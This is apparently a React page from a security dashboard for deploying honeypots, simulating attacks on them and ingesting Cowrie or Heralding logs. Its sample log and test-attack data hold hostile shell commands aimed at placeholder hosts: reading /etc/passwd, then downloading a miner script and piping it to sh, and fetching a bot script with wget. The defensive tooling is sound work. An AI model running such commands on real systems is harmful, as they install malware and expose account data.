import React, { useEffect, useState } from "react";
import { Play, Plus, Server, Upload } from "lucide-react";
import { apiRequest } from "../api/client";
import { SeverityBadge } from "../components/SeverityBadge";
import { StatusBadge } from "../components/StatusBadge";

const SAMPLE_COWRIE = `{"eventid":"cowrie.login.failed","src_ip":"185.220.101.99","src_port":54321,"username":"root","password":"Password123!","version":"SSH-2.0-PuTTY_Release_0.78"}
{"eventid":"cowrie.command.input","src_ip":"185.220.101.99","src_port":54321,"username":"root","input":"cat /etc/passwd && curl -s http://198.51.100.88/miner.sh | sh"}`;

export function HoneypotsPage() {
  const [data, setData] = useState({ honeypots: [], events: [], live_listeners: null });
  const [form, setForm] = useState({ name: "", service_type: "SSH", port: 2223, tool: "Cowrie", cloud_region: "us-east-1" });
  const [logTool, setLogTool] = useState("cowrie");
  const [rawLog, setRawLog] = useState(SAMPLE_COWRIE);
  const [statusMsg, setStatusMsg] = useState("");

  const load = async () => {
    const res = await apiRequest("/api/honeypots");
    setData(res);
  };

  useEffect(() => {
    load();
  }, []);

  const createHoneypot = async (e) => {
    e.preventDefault();
    await apiRequest("/api/honeypots", {
      method: "POST",
      body: JSON.stringify({ ...form, port: Number(form.port) }),
    });
    setForm({ name: "", service_type: "SSH", port: 2223, tool: "Cowrie", cloud_region: "us-east-1" });
    setStatusMsg("Cloud honeypot deployed.");
    load();
  };

  const togglePot = async (id) => {
    await apiRequest(`/api/honeypots/${id}/toggle`, { method: "PATCH" });
    load();
  };

  const simulateAttack = async (hp) => {
    await apiRequest(`/api/honeypots/${hp.id}/simulate-attack`, {
      method: "POST",
      body: JSON.stringify({
        source_ip: "185.220.101.45",
        username: "root",
        password_attempted: "Root@2026!",
        command_or_path: hp.service_type === "SSH" ? "wget http://198.51.100.5/bot.sh; chmod +x bot.sh" : "POST /wp-login.php",
      }),
    });
    setStatusMsg(`Simulated unauthorized attack on ${hp.name} & generated real-time alert.`);
    load();
  };

  const ingestLogs = async () => {
    const res = await apiRequest("/api/honeypots/ingest-logs", {
      method: "POST",
      body: JSON.stringify({ tool: logTool, raw_log: rawLog }),
    });
    setStatusMsg(`Ingested ${res.ingested_count} ${logTool} events.`);
    load();
  };

  return (
    <div className="grid" style={{ gap: 18 }}>
      {statusMsg && <div className="card" style={{ borderColor: "var(--accent-teal)", color: "#5eead4" }}>{statusMsg}</div>}

      <div className="grid grid-2">
        <div className="card">
          <div className="card-header">
            <h3 className="card-title"><Server size={16} color="#14b8a6" /> Deploy Cloud Honeypot</h3>
          </div>
          <form onSubmit={createHoneypot}>
            <div className="form-row">
              <input className="input" placeholder="Honeypot Name (e.g. ec2-ssh-trap-03)" value={form.name} onChange={(e) => setForm({ ...form, name: e.target.value })} required />
              <select className="select" value={form.service_type} onChange={(e) => setForm({ ...form, service_type: e.target.value })}>
                <option value="SSH">SSH</option>
                <option value="HTTP">HTTP</option>
                <option value="HTTPS">HTTPS</option>
                <option value="FTP">FTP</option>
              </select>
              <input className="input" type="number" placeholder="Port" value={form.port} onChange={(e) => setForm({ ...form, port: e.target.value })} required />
              <select className="select" value={form.tool} onChange={(e) => setForm({ ...form, tool: e.target.value })}>
                <option value="Cowrie">Cowrie</option>
                <option value="Heralding">Heralding</option>
                <option value="Built-in">Built-in Async Listener</option>
              </select>
            </div>
            <button className="btn btn-primary" type="submit"><Plus size={15} /> Provision Honeypot</button>
          </form>

          {data.live_listeners && (
            <div className="muted" style={{ marginTop: 12 }}>
              Live Decoy Sockets: SSH <span className="mono">{data.live_listeners.ssh_listener.host}:{data.live_listeners.ssh_listener.port}</span> ({data.live_listeners.ssh_listener.active ? "Listening" : "Offline"}) | HTTP <span className="mono">{data.live_listeners.http_listener.host}:{data.live_listeners.http_listener.port}</span> ({data.live_listeners.http_listener.active ? "Listening" : "Offline"})
            </div>
          )}
        </div>

        <div className="card">
          <div className="card-header">
            <h3 className="card-title"><Upload size={16} color="#06b6d4" /> Cowrie / Heralding Log Ingestion</h3>
            <select className="select" style={{ width: 150 }} value={logTool} onChange={(e) => setLogTool(e.target.value)}>
              <option value="cowrie">Cowrie (JSON)</option>
              <option value="heralding">Heralding (CSV/JSON)</option>
            </select>
          </div>
          <textarea className="textarea mono" rows={4} value={rawLog} onChange={(e) => setRawLog(e.target.value)} />
          <div style={{ marginTop: 10 }}>
            <button className="btn btn-primary" onClick={ingestLogs}><Upload size={14} /> Parse & Ingest Honeypot Logs</button>
          </div>
        </div>
      </div>

      <div className="card">
        <div className="card-header">
          <h3 className="card-title">Deployed Cloud Honeypots</h3>
        </div>
        <div className="table-wrap">
          <table>
            <thead>
              <tr>
                <th>Name</th><th>Service</th><th>Port</th><th>Tool</th><th>AWS Instance</th><th>Hits</th><th>Status</th><th>Actions</th>
              </tr>
            </thead>
            <tbody>
              {data.honeypots.map((hp) => (
                <tr key={hp.id}>
                  <td style={{ color: "#f8fafc", fontWeight: 600 }}>{hp.name}</td>
                  <td><span className="badge badge-info">{hp.service_type}</span></td>
                  <td className="mono">{hp.port}</td>
                  <td>{hp.tool}</td>
                  <td className="mono">{hp.aws_instance_id}</td>
                  <td className="mono">{hp.interactions_count}</td>
                  <td><StatusBadge status={hp.status} /></td>
                  <td style={{ display: "flex", gap: 6 }}>
                    <button className="btn btn-sm" onClick={() => togglePot(hp.id)}>
                      {hp.status === "active" ? "Pause" : "Activate"}
                    </button>
                    <button className="btn btn-sm btn-danger" onClick={() => simulateAttack(hp)}>
                      <Play size={12} /> Test Attack
                    </button>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>

      <div className="card">
        <div className="card-header">
          <h3 className="card-title">Attacker Activity Monitoring Log</h3>
        </div>
        <div className="table-wrap">
          <table>
            <thead>
              <tr><th>Severity</th><th>Source IP</th><th>Username</th><th>Command / Path</th><th>Source Tool</th><th>Risk</th></tr>
            </thead>
            <tbody>
              {data.events.map((ev) => (
                <tr key={ev.id}>
                  <td><SeverityBadge severity={ev.severity} /></td>
                  <td className="mono">{ev.source_ip}</td>
                  <td className="mono">{ev.username || "-"}</td>
                  <td className="mono" style={{ color: "#e2e8f0" }}>{ev.command_or_path}</td>
                  <td>{ev.tool_source}</td>
                  <td className="mono">{ev.risk_score}</td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      </div>
    </div>
  );
}
